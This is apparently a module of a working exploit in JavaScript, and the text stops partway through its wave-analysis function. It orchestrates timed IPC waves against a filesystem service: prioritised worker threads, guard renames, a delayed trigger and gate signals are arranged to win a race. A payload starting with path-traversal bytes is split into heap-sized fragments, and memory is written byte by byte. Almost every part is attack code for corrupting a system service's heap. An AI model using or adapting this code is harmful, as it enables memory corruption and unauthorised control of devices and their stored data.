import coreRuntime from "../runtime.mjs";
import {DEFAULT_TRIGGER_DELAY_NS, describeDose, learnPinCost} from "../config.mjs";

const {
    FRAME_SENTINEL,
    MCPY,
    SEND,
    SETB,
    SIGNAL,
    SLEEP,
    TICK,
    WAIT,
    allocPage,
    checkWindow,
    closeHandle,
    cmifReply,
    collectSpans,
    extractRoleTimings,
    prepPacket,
    qualifyOverlap,
    read32,
    read64,
    read8,
    readAllocationCounters,
    readFrameResult,
    roleSendCode,
    sendIPC,
    ticksToUs,
    write32,
    write64,
    write8,
    writeStr,
    writeXDesc
} = coreRuntime;

// ----- Wave planning and configuration -----

/** Check that marker content and its terminator fit in the payload fragments. */
function isValidMarkerRange(markerOffset, contentLength, trailingBytes, payloadLimit) {
    if (!Number.isSafeInteger(markerOffset) || !Number.isSafeInteger(contentLength) ||
        !Number.isSafeInteger(trailingBytes) || !Number.isSafeInteger(payloadLimit)) {
        return false;
    }

    if (markerOffset < 4 || contentLength < 0 || trailingBytes < 0 || payloadLimit < 0) {
        return false;
    }

    const payloadEnd = markerOffset + contentLength + trailingBytes;
    return Number.isSafeInteger(payloadEnd) && payloadEnd <= payloadLimit;
}

/**
 * Roles a wave launches, in priority order: index 0 gets the highest priority.
 *
 * The candidate-read slot is only added when a wave asks for it, and it is inserted just
 * before the trigger rather than appended, so the trigger stays last and keeps the lowest
 * priority of the wave. Every other role keeps its index. Only the trigger moves, from the
 * last position of the production list to the last position of the extended one, which
 * costs it one priority step and no consumer reads that absolute value.
 */
export function rolesForWave(config, includeCandidateRead) {
    var base = config.workerRoles.slice();

    if (!includeCandidateRead) {
        return base;
    }

    var role = config.CANDIDATE_READ_ROLE;

    if (base.indexOf(role) >= 0) {
        return base;
    }

    var triggerAt = base.indexOf(12);

    if (triggerAt < 0) {
        return base.concat([role]);
    }

    return base.slice(0, triggerAt).concat([role], base.slice(triggerAt));
}

/** Build one worker plan per role: the packet, the handle and the frame steps it sends. */
export function buildPlans(input) {
    const config = input.config;
    const REQ = input.REQ;
    const clearPkt = input.clearPkt;
    const gates = input.gates;
    const pinPkt = input.pinPkt;
    const prePkt = input.prePkt;
    const roleHandles = input.roleHandles;
    const rootSession = input.rootSession;
    const triggerBuf = input.triggerBuf;
    /* SLEEP takes nanoseconds, and an unusable entry keeps the calibrated 400 µs. */
    const triggerDelayNs = Number.isSafeInteger(config.TRIGGER_DELAY_NS) && config.TRIGGER_DELAY_NS >= 0
        ? config.TRIGGER_DELAY_NS : DEFAULT_TRIGGER_DELAY_NS;
    var plans = [];

    var candidateReadRole = config.CANDIDATE_READ_IN_WAVE === true
        ? config.CANDIDATE_READ_ROLE : -1;
    /*
     * The guard list owns the dose, so the step lists read it instead of naming slots. The last
     * entry is the one that raises the guard gate: it has the largest delay, so every other
     * guard has queued its rename by the time the trigger is released.
     */
    var guardRoles = Array.isArray(config.GUARD_ROLES) ? config.GUARD_ROLES : [10, 11];
    var guardDelays = Array.isArray(config.guardDelays) ? config.guardDelays : [150000, 300000];
    var lastGuardRole = guardRoles[guardRoles.length - 1];
    /*
     * A release-free plan keeps role 9 alive for its counter probes and its gate signal, and
     * drops the release send: the group it would release is already released, and its chunks
     * are the run the wave is about to shoot at. Nothing else in the choreography changes, so
     * the guards' and the trigger's waits still find the gate they were built around.
     */
    var releaseFree = input.releaseFree === true;
    /*
     * A copy-sends frame carries K copies, one packet per (carrier role, copy).
     * `copyPackets[role]` holds that role's K request addresses; a role without an entry
     * keeps its shipped plan byte for byte. The trigger is piece 0, and FRAGMENT_ROLES[j]
     * carries piece j + 1, so the gate chain follows the piece order rather than the slot
     * order.
     */
    var copyPackets = Array.isArray(input.copyPackets) ? input.copyPackets : null;
    var copyCarrierRoles = [12].concat(Array.isArray(config.FRAGMENT_ROLES)
        ? config.FRAGMENT_ROLES : [2, 3, 4, 5]);
    var copyPresentRoles = copyPackets
        ? copyCarrierRoles.filter(function(role) {
            return Array.isArray(copyPackets[role]) && copyPackets[role].length > 1;
        })
        : [];
    var lastCopyFragment = copyPresentRoles.length > 1
        ? copyCarrierRoles.indexOf(copyPresentRoles[copyPresentRoles.length - 1]) : -1;
    /*
     * Held roles are the ones that must still be in flight when the first copy leaves: the
     * canary and every dose slot. In the collapsed shape the trigger fires long after the
     * wave launch, so a held role cannot wait on the shipped stagger alone; it raises a word
     * of `heldReadyGate` right before its send and the trigger waits for all of them.
     */
    var collapsedCopies = copyPresentRoles.length > 0;
    var heldReadyRoles = collapsedCopies
        ? [6].concat(guardRoles).filter(function(role) {
            return role !== 12 && config.workerRoles.indexOf(role) >= 0;
        })
        : [];

    for (var i = 0; i < 13; i++) {
        /*
         * The candidate-read slot keeps a real plan even though it is absent from
         * workerRoles: the frame has to carry its WAIT, SLEEP and SEND steps so the wave that
         * does launch it can find its send index and patch its handle.
         */
        if (config.workerRoles.indexOf(i) < 0 && i !== candidateReadRole) {
            plans.push([SLEEP(0)]);
            continue;
        }

        var steps = [WAIT(gates.masterGate)];

        var guardIndex = guardRoles.indexOf(i);

        /*
         * The candidate read waits for the same two gates as the trigger: the group release
         * that frees the reservation hole, then the guard signal that proves the guards have
         * taken their chunks. Only its delay separates it from the trigger.
         */
        if (i === candidateReadRole) {
            steps.push(WAIT(gates.groupReleasedGate));
            steps.push(WAIT(gates.guardLaunchedGate));
            steps.push(SLEEP(Number.isSafeInteger(config.CANDIDATE_READ_DELAY_NS) &&
                config.CANDIDATE_READ_DELAY_NS >= 0 ? config.CANDIDATE_READ_DELAY_NS : 0));
        } else if (guardIndex >= 0) {
            /*
             * A guard waits for the release that frees the reservation hole, then sleeps its
             * own delay. That delay is the guard's position in the dose: it spaces the renames
             * so each one is inside the module's handler, with its two path buffers live,
             * before the trigger asks for its own.
             */
            steps.push(WAIT(gates.groupReleasedGate));
            steps.push(SLEEP(guardDelays[guardIndex]));
        } else if (i < 10) {
            /*
             * Active roles W0-W6 use roleDelays to create server-side overlap.
             * When several workers are runnable on the shared core, priority determines
             * which gets CPU time first. The delays give Commit and Read a head start so
             * they can still be in flight when the guards and trigger run.
             */
            steps.push(SLEEP(config.roleDelays[i]));
        }

        /*
         * W12 has no start delay of its own: it waits for W9's release and W11's guard
         * signal before sampling the abort flags, then sleeps the configured trigger delay.
         * That sleep is the only knob that moves the trigger without moving anything else, so
         * it is the ordering experiment's dose. Its lower priority lets any higher-priority
         * runnable worker run first on the pinned core.
         */
        if (i === 12) {
            steps.push(WAIT(gates.groupReleasedGate));
            steps.push(WAIT(gates.guardLaunchedGate));
            steps.push(SLEEP(triggerDelayNs));
            steps.push(MCPY(gates.spacingDecision,
                            gates.bottleneckFinished, 4));
            steps.push(WAIT(gates.bottleneckDoneGate));
            steps.push(MCPY(gates.sampledCompleted,
                            gates.completedFlag, 4));
            steps.push(MCPY(gates.sampledEarlyHole,
                            gates.earlyHole, 4));
            steps.push(MCPY(0n, gates.sampledCompleted, 4));
            steps.push(MCPY(triggerBuf, gates.zeroByte, 0));
            steps.push(MCPY(0n, gates.sampledEarlyHole, 4));
            steps.push(MCPY(triggerBuf, gates.zeroByte, 0));
            steps.push(MCPY(0n, gates.spacingDecision, 4));
            steps.push(MCPY(triggerBuf, gates.zeroByte, 0));
        }

        // W9 (release): pin, clear, pre-release probes before its main send.
        if (i === 9) {
            steps.push(TICK(), SEND(pinPkt, rootSession), TICK());
            steps.push(TICK(), SEND(clearPkt, rootSession), TICK());
            steps.push(TICK(), SEND(prePkt, rootSession), TICK());
        }

        /*
         * The last guard samples the bottleneck state and raises the guard gate just before its
         * own send. The trigger holds the lowest priority on the pinned core, so the guard
         * queues its rename and blocks in the send before the trigger can run: the gate says
         * "every guard has reached its request", not "every guard has finished".
         */
        if (i === lastGuardRole) {
            steps.push(MCPY(gates.earlyHole,
                            gates.bottleneckFinished, 4));
            steps.push(SIGNAL(gates.guardLaunchedGate));
        }

        // Every worker: timestamp → send → timestamp. A copy carrier repeats it K times.
        if (i !== 9 || !releaseFree) {
            var roleCopyPackets = copyPackets && Array.isArray(copyPackets[i]) &&
                copyPackets[i].length > 1 ? copyPackets[i] : null;

            if (!roleCopyPackets) {
                steps.push(TICK());

                /*
                 * The signal goes out after the opening tick, so the span the gate reads starts
                 * strictly before the trigger's, and the handler is still running when the
                 * trigger fires: it lives ~500 us, the trigger's lead is 20 us.
                 */
                if (heldReadyRoles.indexOf(i) >= 0) {
                    steps.push(SIGNAL(heldReadyWord(gates, i)));
                }

                steps.push(SEND(REQ[i], roleHandles[i]));
                steps.push(TICK());
            } else {
                var pieceIndex = copyCarrierRoles.indexOf(i);
                var waitBank = null;
                var signalBank = null;

                if (pieceIndex === 1) {
                    signalBank = "copyGateA";
                } else if (pieceIndex === 2) {
                    waitBank = "copyGateA";
                    signalBank = "copyGateB";
                } else if (pieceIndex > 2) {
                    waitBank = "copyGateB";
                } else if (pieceIndex === 0) {
                    if (lastCopyFragment === 1) {
                        waitBank = "copyGateA";
                    } else if (lastCopyFragment >= 2) {
                        waitBank = "copyGateB";
                    }
                }

                if (pieceIndex === 0 && heldReadyRoles.length > 0) {
                    for (var held = 0; held < heldReadyRoles.length; held++) {
                        steps.push(WAIT(heldReadyWord(gates, heldReadyRoles[held])));
                    }

                    /*
                     * A held role raises its word just before its own send, so the wait
                     * releases with those sends already queued. The lead keeps the trigger
                     * inside their handlers: each lives ~500 us, the lead is 20 us.
                     */
                    steps.push(SLEEP(20000));
                }

                for (var copy = 0; copy < roleCopyPackets.length; copy++) {
                    /*
                     * The step boundary the wave join used to provide, moved into the wave:
                     * the first fragment of copy k waits until the trigger of copy k-1 has
                     * answered. The header installs one NUL per copy, longest first, so a
                     * later copy whose pieces land before the previous command has read the
                     * file would rewrite 0x42 over a zero an earlier step already installed.
                     */
                    if (pieceIndex === 1 && copy > 0) {
                        steps.push(WAIT(copyGateWord(gates, "copyGateC", copy - 1)));
                    }

                    pushCopySendSteps(steps, roleCopyPackets[copy], roleHandles[i],
                                      waitBank, signalBank, copy, gates,
                                      pieceIndex === 0 ? "copyGateC" : null,
                                      config.COPY_STEP_GAP_NS);
                }
            }
        }

        // Post-send signals.
        if (i === 1) {
            steps.push(SETB(gates.bottleneckFinished, 1));
            steps.push(SIGNAL(gates.bottleneckDoneGate));
        }

        if (i === 9) {
            steps.push(SIGNAL(gates.groupReleasedGate));
        }

        /*
         * The candidate-read role is not a scheduled worker: the flag it would raise is the
         * one the trigger samples for its no-abort guard, and a read that completes early
         * would abort the copy it exists to place. Nothing reads its per-role done flag
         * either, because it is not in workerRoles and therefore not in protectedRoles.
         */
        if (isScheduledWorker(i) && i !== candidateReadRole) {
            steps.push(SETB(gates.completedFlag, 1));
            steps.push(SETB(gates.roleDoneFlags + BigInt(i), 1));
        }

        plans.push(steps);
    }

    return plans;
}



/**
 * The ready word one held role raises just before its send. Keyed by the role number so the
 * address never depends on the order the held list was built in.
 */
function heldReadyWord(gates, role) {
    return gates.heldReadyGate + BigInt(role * 4);
}

/**
 * The address of one copy's synchronization word: word k of one gate bank.
 */
function copyGateWord(gates, bank, copy) {
    return gates[bank] + BigInt(copy * 4);
}

/**
 * Append the steps one carrier role runs for copy k.
 *
 * `waitBank` is the bank the role must see raised before it starts, `signalBank` the one
 * it raises for the next stage. Fragment 1 signals A, fragment 2 waits on A then signals
 * B, later fragments wait on B, and the trigger waits on the bank the last fragment
 * raises. The signal goes out just before the send, because a send blocks until the FS
 * answers: signalling afterwards would release the trigger only once the fragment had
 * already returned, so the pieces of one copy could never be in flight together. It sits
 * ahead of the opening tick so each send stays enclosed by the two timestamps.
 *
 * `chainBank` is the step-boundary bank the trigger raises once its send has answered, so
 * the next copy starts only after this one was read. It goes out after the closing tick,
 * which keeps every send span exactly as the one-copy frame measured it. `chainGapNs`
 * pauses the trigger before that signal, which is the only place the collapsed shape can
 * give the commit's write queue the time the shipped form got between two waves.
 */
function pushCopySendSteps(steps, packet, handle, waitBank, signalBank, copy, gates,
                           chainBank, chainGapNs) {
    if (waitBank) {
        steps.push(WAIT(copyGateWord(gates, waitBank, copy)));
    }

    if (signalBank) {
        steps.push(SIGNAL(copyGateWord(gates, signalBank, copy)));
    }

    steps.push(TICK());
    steps.push(SEND(packet, handle));
    steps.push(TICK());

    if (chainBank) {
        if (Number.isSafeInteger(chainGapNs) && chainGapNs > 0) {
            steps.push(SLEEP(chainGapNs));
        }

        steps.push(SIGNAL(copyGateWord(gates, chainBank, copy)));
    }
}

/**
 * Build one copy step's payload and split it at SLOT_SIZE, the geometry both the shipped
 * trigger and the copy-sends frame use. The fixed PAYLOAD_BYTES pads the payload with inert
 * 0x42 filler, so every step sends the same number of chunks.
 */
function buildCopyPayloadPieces(tailBytes, config, markerOffset) {
    const fragmentRoles = Array.isArray(config.FRAGMENT_ROLES)
        ? config.FRAGMENT_ROLES : [2, 3, 4, 5];
    const maximumPayloadBytes = config.SLOT_SIZE * (fragmentRoles.length + 1);
    const fixedPayloadBytes = Number.isSafeInteger(config.PAYLOAD_BYTES) && config.PAYLOAD_BYTES > 0
        ? config.PAYLOAD_BYTES : 0;

    if (fixedPayloadBytes > 0 && fixedPayloadBytes % config.SLOT_SIZE !== 0) {
        return {configured: false, error: "payload-bytes-not-aligned"};
    }

    if (!Array.isArray(tailBytes) ||
        !isValidMarkerRange(markerOffset, tailBytes.length, 1, maximumPayloadBytes)) {
        return {configured: false, error: "marker-out-of-range"};
    }

    /*
     * The terminator sits right after the tail, so a fixed length only adds 0x42 filler
     * behind it. The copy stops at the NUL, so that filler never reaches the heap, and
     * every step of every attempt sends the same number of bytes.
     */
    const tailEnd = markerOffset + tailBytes.length;
    var payloadLen = fixedPayloadBytes > 0 ? Math.max(tailEnd + 1, fixedPayloadBytes) : tailEnd + 1;

    if (payloadLen > maximumPayloadBytes) {
        return {configured: false, error: "payload-bytes-too-large"};
    }

    var payload = new Array(payloadLen);
    for (var i = 0; i < payloadLen; i++) {
        payload[i] = 0x42;
    }
    payload[0] = 0x2F; payload[1] = 0x2E; payload[2] = 0x2E; payload[3] = 0x5C;
    for (var i = 0; i < tailBytes.length; i++) {
        payload[markerOffset + i] = tailBytes[i];
    }
    payload[tailEnd] = 0;

    var pieces = [];
    for (var at = 0; at < payload.length; at += config.SLOT_SIZE) {
        pieces.push(payload.slice(at, Math.min(at + config.SLOT_SIZE, payload.length)));
    }

    return {configured: true, pieces};
}

/* The inert byte behind the NUL terminator; the copy stops at the NUL, so it never reaches the heap. */
const FILLER_BYTE = 0x42;
const FILLER_WORD = 0x4242424242424242n;

/** Encode eight consecutive payload bytes as one little-endian 64-bit word. */
function payloadWordAt(bytes, offset) {
    let low = 0;
    let high = 0;

    for (let i = 0; i < 4; i++) {
        low |= bytes[offset + i] << (i * 8);
        high |= bytes[offset + 4 + i] << (i * 8);
    }

    return (BigInt(high >>> 0) << 32n) | BigInt(low >>> 0);
}

/**
 * Write one payload piece into its chunk buffer.
 *
 * Every write primitive crosses the JS/loader boundary once per call, so the piece goes out
 * as 64-bit words: a 0x800 slot costs 256 calls, not 2048. The tail that does not fill a
 * word stays on write8 so the write stops exactly at the end of the piece.
 */
function writePieceToBuffer(buffer, bytes) {
    let offset = 0;

    for (; offset + 8 <= bytes.length; offset += 8) {
        write64(buffer + BigInt(offset), payloadWordAt(bytes, offset));
    }

    for (; offset < bytes.length; offset++) {
        write8(buffer + BigInt(offset), BigInt(bytes[offset]));
    }
}

/** Pad a chunk buffer with inert filler, in full words wherever the range allows it. */
function fillBufferWithFiller(buffer, from, to) {
    let offset = from;

    for (; offset < to && (offset & 7) !== 0; offset++) {
        write8(buffer + BigInt(offset), BigInt(FILLER_BYTE));
    }

    for (; offset + 8 <= to; offset += 8) {
        write64(buffer + BigInt(offset), FILLER_WORD);
    }

    for (; offset < to; offset++) {
        write8(buffer + BigInt(offset), BigInt(FILLER_BYTE));
    }
}

/** Lay one copy step's bytes into the trigger and fragment buffers. */
export function configurePayload(tailBytes, input) {
    const config = input.config;
    const REQ = input.REQ;
    const fragmentBufs = input.fragmentBufs;
    const triggerBuf = input.triggerBuf;
    const markerOffset = input.markerOffset;
    const fragmentRoles = Array.isArray(config.FRAGMENT_ROLES)
        ? config.FRAGMENT_ROLES : [2, 3, 4, 5];
    const payload = buildCopyPayloadPieces(tailBytes, config, markerOffset);

    if (!payload.configured) {
        return payload;
    }

    const pieces = payload.pieces;

    /*
     * The plan names its spare roles explicitly; without a plan, every path slot the pieces do
     * not reach is a spare, which is the fixed four-role layout the production wave ships.
     */
    const spareRoles = Array.isArray(config.SPARE_PATH_ROLES) ? config.SPARE_PATH_ROLES
        : fragmentRoles.slice(pieces.length - 1);

    writePieceToBuffer(triggerBuf, pieces[0]);

    for (var piece = 1; piece < pieces.length; piece++) {
        const role = fragmentRoles[piece - 1];

        if (!Number.isInteger(role)) {
            return {configured: false, error: "payload-piece-without-role"};
        }

        writePieceToBuffer(fragmentBufs[piece - 1], pieces[piece]);
        writeXDesc(REQ[role], 8, fragmentBufs[piece - 1],
                   pieces[piece].length);
    }

    /*
     * A path shorter than the roles that could carry it leaves those roles with nothing to
     * carry, and their packets still hold the 0x800 descriptor written at setup. Left alone
     * they would append stale bytes to the path, so each spare role sends a single filler
     * byte instead: the role count and every gate stay exactly as they are. Spare roles keep
     * their own buffer, which no path piece uses, exactly as the fixed four-role plan did.
     */
    for (const role of spareRoles) {
        /* Path slots start at role 2, so the buffer index is the slot minus two. */
        const buffer = fragmentBufs[role - 2];

        if (buffer !== undefined && buffer !== null) {
            writeXDesc(REQ[role], 8, buffer, 1);
        }
    }

    return {configured: true};
}

/** Whether the setup material can carry a copy-sends frame at all. */
function isCopyFrameMaterial(copySends, segments) {
    return Boolean(copySends) &&
        Array.isArray(copySends.roles) &&
        Array.isArray(copySends.buffers) &&
        Array.isArray(copySends.requests) &&
        Array.isArray(segments);
}

/**
 * Lay the first K copy steps across the carrier requests prepared at setup.
 *
 * A copy's path is split at SLOT_SIZE: piece 0 goes to the trigger (role 12) and piece j
 * to FRAGMENT_ROLES[j - 1]. Each (piece, copy) pair owns one request with a single
 * SLOT_SIZE descriptor, because one message cannot carry more than 0x1000 bytes of
 * descriptor data. The tail sits at `markerOffset`, followed by the NUL terminator and
 * inert 0x42 filler; the buffer is padded to SLOT_SIZE so the descriptor length matches
 * the bytes the request declares.
 *
 * @param {Array<{bytes: number[]}|number[]>} segments Copy steps to write, one per copy.
 * @param {object} input Config, marker offset and the `copySends` material from setup.
 * @returns {{configured: boolean, error?: string}}
 */
export function configureCopyFrame(segments, input) {
    const config = input.config;
    const markerOffset = input.markerOffset;
    const copySends = input.copySends;

    if (!isCopyFrameMaterial(copySends, segments)) {
        return {configured: false, error: "copy-frame-unavailable"};
    }

    const roles = copySends.roles;

    if (!roles.length || segments.length > copySends.count) {
        return {configured: false, error: "copy-frame-shortage"};
    }

    for (let k = 0; k < segments.length; k++) {
        const segment = segments[k];
        const tailBytes = segment && Array.isArray(segment.bytes) ? segment.bytes : segment;
        const payload = buildCopyPayloadPieces(tailBytes, config, markerOffset);

        if (!payload.configured) {
            return payload;
        }

        if (payload.pieces.length !== roles.length) {
            return {configured: false, error: "copy-frame-geometry-mismatch"};
        }

        for (let piece = 0; piece < roles.length; piece++) {
            const buffers = copySends.buffers[piece];
            const requests = copySends.requests[piece];

            if (!Array.isArray(buffers) || !Array.isArray(requests) ||
                buffers[k] === undefined || requests[k] === undefined) {
                return {configured: false, error: "copy-frame-shortage"};
            }

            const pieceBytes = payload.pieces[piece];
            const buffer = buffers[k];

            writePieceToBuffer(buffer, pieceBytes);
            fillBufferWithFiller(buffer, pieceBytes.length, config.SLOT_SIZE);

            writeXDesc(requests[k], 8, buffer, config.SLOT_SIZE, 0);
        }
    }

    return {configured: true};
}

/**
 * Check that both paths of a pair resolve as absent, so neither rename can land on
 * an existing entry. The diagnostics stay in the result and never reach the log.
 */
export function checkPathPairQuiet(path0, size0, path1, size1, input) {
    const savedHandle = input.savedHandle;
    var controlPkt = allocPage(0x2000);
    var p0 = allocPage(0x1000);
    var p1 = allocPage(0x1000);
    writeStr(p0, path0);
    writeStr(p1, path1);
    prepPacket(controlPkt, (4 | (2 << 16)) >>> 0, 8,
               [[32, 0x49434653], [40, 5]]);
    writeXDesc(controlPkt, 8, p0, size0, 0);
    writeXDesc(controlPkt, 16, p1, size1, 1);
    var transport = Number(sendIPC(savedHandle, controlPkt)) >>> 0;
    var result = transport === 0
        ? Number(cmifReply(controlPkt).result) >>> 0 : 0xFFFFFFFF;
    var ok = transport === 0 && result === 0x202;

    if (input.returnDiagnostics === true) {
        return {ok: ok, transport: transport, result: result};
    }

    return ok;
}

function snapshotRenamePathBuffers(pathBuffers) {
    if (!pathBuffers) {
        return null;
    }

    var names = ["fillerSource", "fillerDestination",
        "guardSource", "guardDestination"];
    var snapshots = Object.create(null);
    for (var ni = 0; ni < names.length; ni++) {
        var name = names[ni];
        var spec = pathBuffers[name];

        if (!spec || spec.address == null || !Number.isFinite(spec.size)) {
            snapshots[name] = {available: false};
            continue;
        }

        var hash = 0x811C9DC5;
        var firstNul = -1;
        var firstDiff = null;
        for (var offset = 0; offset < spec.size; offset += 4) {
            var word = Number(read32(spec.address + BigInt(offset))) >>> 0;
            for (var byteIndex = 0; byteIndex < 4 &&
                offset + byteIndex < spec.size; byteIndex++) {
                var byte = (word >>> (byteIndex * 8)) & 0xFF;
                var absoluteIndex = offset + byteIndex;
                hash = Math.imul(hash ^ byte, 0x01000193) >>> 0;

                if (byte === 0 && firstNul < 0) {
                    firstNul = absoluteIndex;
                }

                var expectedByte = null;

                if (typeof spec.expected === "string") {
                    if (absoluteIndex < spec.expected.length) {
                        expectedByte = spec.expected.charCodeAt(absoluteIndex);
                    } else if (absoluteIndex === spec.expected.length &&
                        spec.expected.length < spec.size) {
                        expectedByte = 0;
                    }
                }

                if (expectedByte !== null && byte !== expectedByte &&
                    firstDiff === null) {
                    firstDiff = {offset: absoluteIndex,
                        expected: expectedByte, actual: byte};
                }
            }
        }
        snapshots[name] = {
            available: true,
            hash: hash >>> 0,
            size: spec.size,
            firstNul: firstNul,
            matchesExpected: firstDiff === null,
            firstDiff: firstDiff
        };
    }
    return snapshots;
}

function snapshotRenameDescriptors(REQ, pathBuffers, workerRoles) {
    if (!REQ || !pathBuffers) {
        return null;
    }

    var allRoles = [
        {role: 7, first: "fillerSource", second: "fillerDestination"},
        {role: 8, first: "fillerSource", second: "fillerDestination"},
        {role: 10, first: "guardSource", second: "guardDestination"},
        {role: 11, first: "guardSource", second: "guardDestination"}
    ];
    var roles = workerRoles
        ? allRoles.filter(function(r) {
            return workerRoles.indexOf(r.role) >= 0;
        })
        : allRoles;
    var output = [];
    var allMatch = true;
    for (var ri = 0; ri < roles.length; ri++) {
        var role = roles[ri];
        var record = {role: role.role, descriptors: []};
        var names = [role.first, role.second];
        for (var di = 0; di < 2; di++) {
            var offset = 8 + di * 8;
            var word0 = Number(read32(REQ[role.role] + BigInt(offset))) >>> 0;
            var word1 = Number(read32(REQ[role.role] + BigInt(offset + 4))) >>> 0;
            var spec = pathBuffers[names[di]];
            var address = BigInt(word1) |
                (BigInt((word0 >>> 12) & 0xF) << 32n) |
                (BigInt((word0 >>> 6) & 0x7) << 36n);
            var expectedAddress = spec ? BigInt(spec.address) : null;
            var expectedWord0 = spec
                ? (((spec.size << 16) |
                    (Number((expectedAddress >> 36n) & 0x7n) << 6) |
                    (Number((expectedAddress >> 32n) & 0xFn) << 12) |
                    di) >>> 0)
                : null;
            var expectedWord1 = spec
                ? Number(expectedAddress & 0xFFFFFFFFn) >>> 0 : null;
            var descriptor = {
                word0: word0,
                word1: word1,
                index: word0 & 0x3F,
                size: word0 >>> 16,
                address: address,
                expectedIndex: di,
                expectedSize: spec ? spec.size : null,
                expectedAddress: expectedAddress,
                expectedWord0: expectedWord0,
                expectedWord1: expectedWord1
            };
            descriptor.matchesExpected = Boolean(spec &&
                word0 === expectedWord0 && word1 === expectedWord1);

            if (!descriptor.matchesExpected) {
                allMatch = false;
            }

            record.descriptors.push(descriptor);
        }
        output.push(record);
    }
    return {allMatch: allMatch, roles: output};
}

/**
 * Snapshot the rename buffers and descriptors before a wave sends. A later
 * comparison can then tell a write that landed from a packet that got trampled.
 */
export function captureRenameInputState(REQ, pathBuffers, workerRoles) {
    return {
        buffers: snapshotRenamePathBuffers(pathBuffers),
        descriptors: snapshotRenameDescriptors(REQ, pathBuffers, workerRoles)
    };
}

/** Ask the save filesystem for the canary entry, which must still be a file. */
export function queryCanaryHealth(input) {
    const canaryPath = input.canaryPath;
    const savedHandle = input.savedHandle;
    const setupPath = input.setupPath;
    const setupPkt = input.setupPkt;
    writeStr(setupPath, canaryPath);
    prepPacket(setupPkt, (4 | (1 << 16)) >>> 0, 8, []);
    writeXDesc(setupPkt, 8, setupPath, canaryPath.length + 1);
    write32(setupPkt + 0x10n, 0x49434653n);
    write32(setupPkt + 0x18n, 7n);
    var transport = Number(sendIPC(savedHandle, setupPkt)) >>> 0;

    if (transport !== 0) {
        return { transport: transport, result: 0xFFFFFFFF, type: -1 };
    }

    var reply = cmifReply(setupPkt);
    var type = reply.result === 0
        ? (Number(read32(setupPkt + BigInt(reply.data))) >>> 0) : -1;
    return { transport: transport, result: reply.result, type: type };
}

/**
 * Split a byte sequence into its nul-write steps, the unit the copy waves use to
 * grow the path one field at a time.
 */
export function nulWrites(desired) {
    var last = -1;
    for (var i = desired.length - 1; i >= 0; i--) {
        if (desired[i] !== 0) {
            last = i;
            break;
        }
    }

    if (last + 1 >= desired.length) {
        throw new Error("nulWrites: needs trailing zero");
    }

    var ends = [last + 1];
    for (var end = last; end >= 0; end--) {
        if (desired[end] === 0) {
            ends.push(end);
        }
    }
    return ends.map(function(end) {
        var bytes = [];
        for (var i = 0; i < end; i++) {
            bytes.push(desired[i] || 0x42);
        }
        return { end: end, bytes: bytes };
    });
}

// ----- Wave result analysis -----

/**
 * Read a joined wave back and decide every gate in one place.
 *
 * The order below follows the evidence: overlap spans first, then the W9 support
 * replies, then the heap counters, then each role's result. The `checkWindow` call
 * at the end turns that evidence into named gates, so a rejection names the check
 * that failed instead of returning a bare false.
 *
 * Returns the gate verdict, the pin handle the next wave has to reuse, and the
 * counter vectors the timing fit reads.
 */
export function analyzeWave(profile, wave, waveData, group, createPinThisWave, input) {
    const config = input.config;
    const REQ = input.REQ;
    const clearPkt = input.clearPkt;
    const clearSendIndex = input.clearSendIndex;
    const gates = input.gates;
    let pinFirstWaveQualified = input.pinFirstWaveQualified;
    let pinHandle = input.pinHandle;
    const pinPkt = input.pinPkt;
    const pinSendIndex = input.pinSendIndex;
    const pktBuf = input.pktBuf;
    const prePkt = input.prePkt;
    const preSendIndex = input.preSendIndex;
    const rootSession = input.rootSession;
    const sendIndices = input.sendIndices;
    /*
     * A collapsed copy wave sends the same role several times. The span must cover the whole
     * phase, not its last send, or every single-send role reads as "gone" no matter how the
     * wave is built (measured 2026-12-12: three anchoring attempts, dose stuck at 0/4).
     */
    const firstSendIndices = Array.isArray(input.firstSendIndices)
        ? input.firstSendIndices : sendIndices;
    const canaryPath = input.canaryPath;
    const savedHandle = input.savedHandle;
    const setupPath = input.setupPath;
    const setupPkt = input.setupPkt;
    var renameInputDiagnostics = null;

    if (input.renamePathBuffers && input.renameInputBefore) {
        var renameBufferAfter = snapshotRenamePathBuffers(input.renamePathBuffers);
        var renameBufferNames = ["fillerSource", "fillerDestination",
            "guardSource", "guardDestination"];
        var changedRenameBuffers = [];
        var unexpectedRenameBuffers = [];
        for (var rbi = 0; rbi < renameBufferNames.length; rbi++) {
            var bufferName = renameBufferNames[rbi];
            var beforeBuffer = input.renameInputBefore.buffers?.[bufferName];
            var afterBuffer = renameBufferAfter?.[bufferName];

            if (!beforeBuffer?.available || !afterBuffer?.available) {
                unexpectedRenameBuffers.push(bufferName + ":unavailable");
                continue;
            }

            if (beforeBuffer.hash !== afterBuffer.hash) {
                changedRenameBuffers.push(bufferName);
            }

            if (!beforeBuffer.matchesExpected || !afterBuffer.matchesExpected) {
                var mismatch = !afterBuffer.matchesExpected
                    ? afterBuffer.firstDiff : beforeBuffer.firstDiff;
                unexpectedRenameBuffers.push(bufferName + "@" +
                    (mismatch ? mismatch.offset : "unknown"));
            }
        }
        var descriptorSnapshot = input.renameInputBefore.descriptors;
        renameInputDiagnostics = {
            before: input.renameInputBefore.buffers,
            after: renameBufferAfter,
            changedBuffers: changedRenameBuffers,
            unexpectedBuffers: unexpectedRenameBuffers,
            descriptors: descriptorSnapshot,
            descriptorsOk: Boolean(descriptorSnapshot?.allMatch),
            buffersUnchanged: changedRenameBuffers.length === 0,
            buffersMatchExpected: unexpectedRenameBuffers.length === 0
        };
    }

    var canonicalResultCode = function(result) {
        var raw = Number(result) >>> 0;
        return raw === 0xFFFFFFFF ? raw : raw & 0x3FFFFF;
    };
    var spans = collectSpans(waveData.frames, sendIndices, config.roleLabels,
                             firstSendIndices);
    var trigSpan = null;
    for (var si = 0; si < spans.length; si++) {
        if (spans[si].name === "trigger") {
            trigSpan = spans[si];
        }
    }
    var overlap = qualifyOverlap(spans, trigSpan, config.overlapRoles,
                                 config.throughRoles, config.heldRoles);
    /*
     * The dose is read before the gates because the collapsed shape's margin gate falls back to
     * it: every slot live at the trigger is what the margin was there to prove.
     */
    var roleTimings = extractRoleTimings(spans, trigSpan);
    /*
     * The dose is what the guards held at the copy, not what the config asked for: a guard that
     * queued late or finished early under-delivers without failing any other gate.
     */
    var guardLabelList = (Array.isArray(config.GUARD_ROLES) ? config.GUARD_ROLES : [10, 11])
        .map(function(role) {
            return config.roleLabels[role];
        });
    var dose = describeDose({roleTimings: roleTimings, guardLabels: guardLabelList});

    var scv = Number(read32(gates.sampledCompleted)) >>> 0;
